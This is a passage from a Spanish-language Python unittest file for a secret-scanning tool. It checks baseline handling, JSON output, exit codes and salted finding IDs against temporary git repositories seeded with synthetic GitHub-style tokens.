            with redirect_stdout(buf_out), redirect_stderr(buf_err):
                codigo = va.main([str(repo), "--json", "-"])
            self.assertEqual(codigo, va.SALIDA_LIMPIA)
            datos = json.loads(buf_out.getvalue())
            self.assertEqual(datos["hallazgos"], [])
            self.assertGreaterEqual(datos["suprimidos"], 1)
            self.assertIn("Suprimidas", buf_err.getvalue())

    def test_baseline_escribir_leer_y_solo_reporta_nuevos(self) -> None:
        token = _crear_token_github()
        nuevo = _crear_token_github("zZ9yY8xX7")
        with tempfile.TemporaryDirectory() as tmp:
            raiz = Path(tmp)
            repo = _init_repo(raiz / "repo")
            (repo / "a.py").write_text(f'TOKEN="{token}"\n', encoding="utf-8")
            # .env sin valores sensibles: detectado por ruta, debe entrar en el baseline igualmente.
            (repo / ".env").write_text("X=1\n", encoding="utf-8")
            _ejecutar_git(repo, "add", "a.py")
            _ejecutar_git(repo, "commit", "-m", "init")
            bl = raiz / "baseline.json"

            with redirect_stdout(io.StringIO()), redirect_stderr(io.StringIO()):
                codigo = va.main([str(repo), "--escribir-baseline", str(bl)])
            self.assertEqual(codigo, va.SALIDA_HALLAZGOS)
            contenido = bl.read_text(encoding="utf-8")
            datos = json.loads(contenido)
            self.assertEqual(datos["version"], 1)
            self.assertRegex(datos["sal"], r"^[0-9a-f]{32}$")
            self.assertTrue(any(e["archivo"] == "a.py" for e in datos["entradas"]))
            self.assertTrue(any(e["archivo"] == ".env" for e in datos["entradas"]))
            self.assertTrue(all(len(e["id"]) == 12 for e in datos["entradas"]))
            # El JSON de baseline no contiene el secreto ni su cuerpo en claro.
            self.assertNotIn(token, contenido)
            self.assertNotIn(token[4:], contenido)

            # Sin cambios: lo conocido se omite y el código de salida es limpio (también con --sin-huella).
            for extra in ([], ["--sin-huella"]):
                buf_out, buf_err = io.StringIO(), io.StringIO()
                with redirect_stdout(buf_out), redirect_stderr(buf_err):
                    codigo = va.main([str(repo), "--baseline", str(bl), "--json", "-", *extra])
                self.assertEqual(codigo, va.SALIDA_LIMPIA)
                datos_json = json.loads(buf_out.getvalue())
                self.assertEqual(datos_json["hallazgos"], [])
                self.assertGreaterEqual(datos_json["ignorados_baseline"], 2)
                self.assertIn("Ignorados por baseline", buf_err.getvalue())

            # Un secreto nuevo sí se reporta; el ya registrado sigue omitido.
            (repo / "b.py").write_text(f'TOKEN="{nuevo}"\n', encoding="utf-8")
            _ejecutar_git(repo, "add", "b.py")
            _ejecutar_git(repo, "commit", "-m", "nuevo")
            buf_out = io.StringIO()
            with redirect_stdout(buf_out), redirect_stderr(io.StringIO()):
                codigo = va.main([str(repo), "--baseline", str(bl), "--json", "-"])
            self.assertEqual(codigo, va.SALIDA_HALLAZGOS)
            archivos = {h["archivo"] for h in json.loads(buf_out.getvalue())["hallazgos"]}
            self.assertEqual(archivos, {"b.py"})

    def test_baseline_no_sobrescribe_un_archivo_existente(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            raiz = Path(tmp)
            destino = raiz / "fuente.py"
            contenido = b"print(42)\n"
            destino.write_bytes(contenido)
            with redirect_stdout(io.StringIO()), redirect_stderr(io.StringIO()):
                codigo = va.main([str(raiz), "--escribir-baseline", str(destino)])
            self.assertEqual(codigo, va.SALIDA_FALLA)
            self.assertEqual(destino.read_bytes(), contenido)

    def test_baseline_y_json_no_comparten_destino(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            raiz = Path(tmp)
            destino = raiz / "informe.json"
            with redirect_stdout(io.StringIO()), redirect_stderr(io.StringIO()):
                codigo = va.main([str(raiz), "--json", str(destino), "--escribir-baseline", str(destino)])
            self.assertEqual(codigo, va.SALIDA_USO)
            self.assertFalse(destino.exists())

    def test_baseline_invalido_devuelve_uso(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            raiz = Path(tmp)
            sal = "ab" * 16
            casos = {
                "inexistente": None,
                "json_roto": "{no es json",
                "version": json.dumps({"version": 2, "sal": sal, "entradas": []}),
                "sal": json.dumps({"version": 1, "sal": "zz", "entradas": []}),
                "id": json.dumps(
                    {"version": 1, "sal": sal, "entradas": [{"archivo": "a", "regla": "r", "categoria": "c", "id": "no"}]}
                ),
            }
            for nombre, contenido in casos.items():
                ruta = raiz / f"{nombre}.json"
                if contenido is not None:
                    ruta.write_text(contenido, encoding="utf-8")
                err = io.StringIO()
                with redirect_stdout(io.StringIO()), redirect_stderr(err):
                    codigo = va.main([str(raiz), "--baseline", str(ruta)])
                self.assertEqual(codigo, va.SALIDA_USO, nombre)
                self.assertTrue(err.getvalue().strip(), nombre)
            with self.assertRaises(ValueError):
                va.auditar(str(raiz), ids_baseline={"a" * 12})

    def test_escanear_contenido_con_sal_devuelve_id_estable_sin_secreto(self) -> None:
        token = _crear_token_github()
        contenido = f'TOKEN="{token}"\n'.encode("utf-8")
        con_sal = va.escanear_contenido(contenido, "app.py", sal="ab" * 16)
        self.assertTrue(con_sal)
        self.assertTrue(all(len(r["id"]) == 12 for r in con_sal))
        self.assertEqual(con_sal, va.escanear_contenido(contenido, "app.py", sal="ab" * 16))
        self.assertNotEqual(con_sal[0]["id"], va.escanear_contenido(contenido, "app.py", sal="cd" * 16)[0]["id"])
        self.assertNotIn("id", va.escanear_contenido(contenido, "app.py")[0])


if __name__ == "__main__":
    unittest.main()
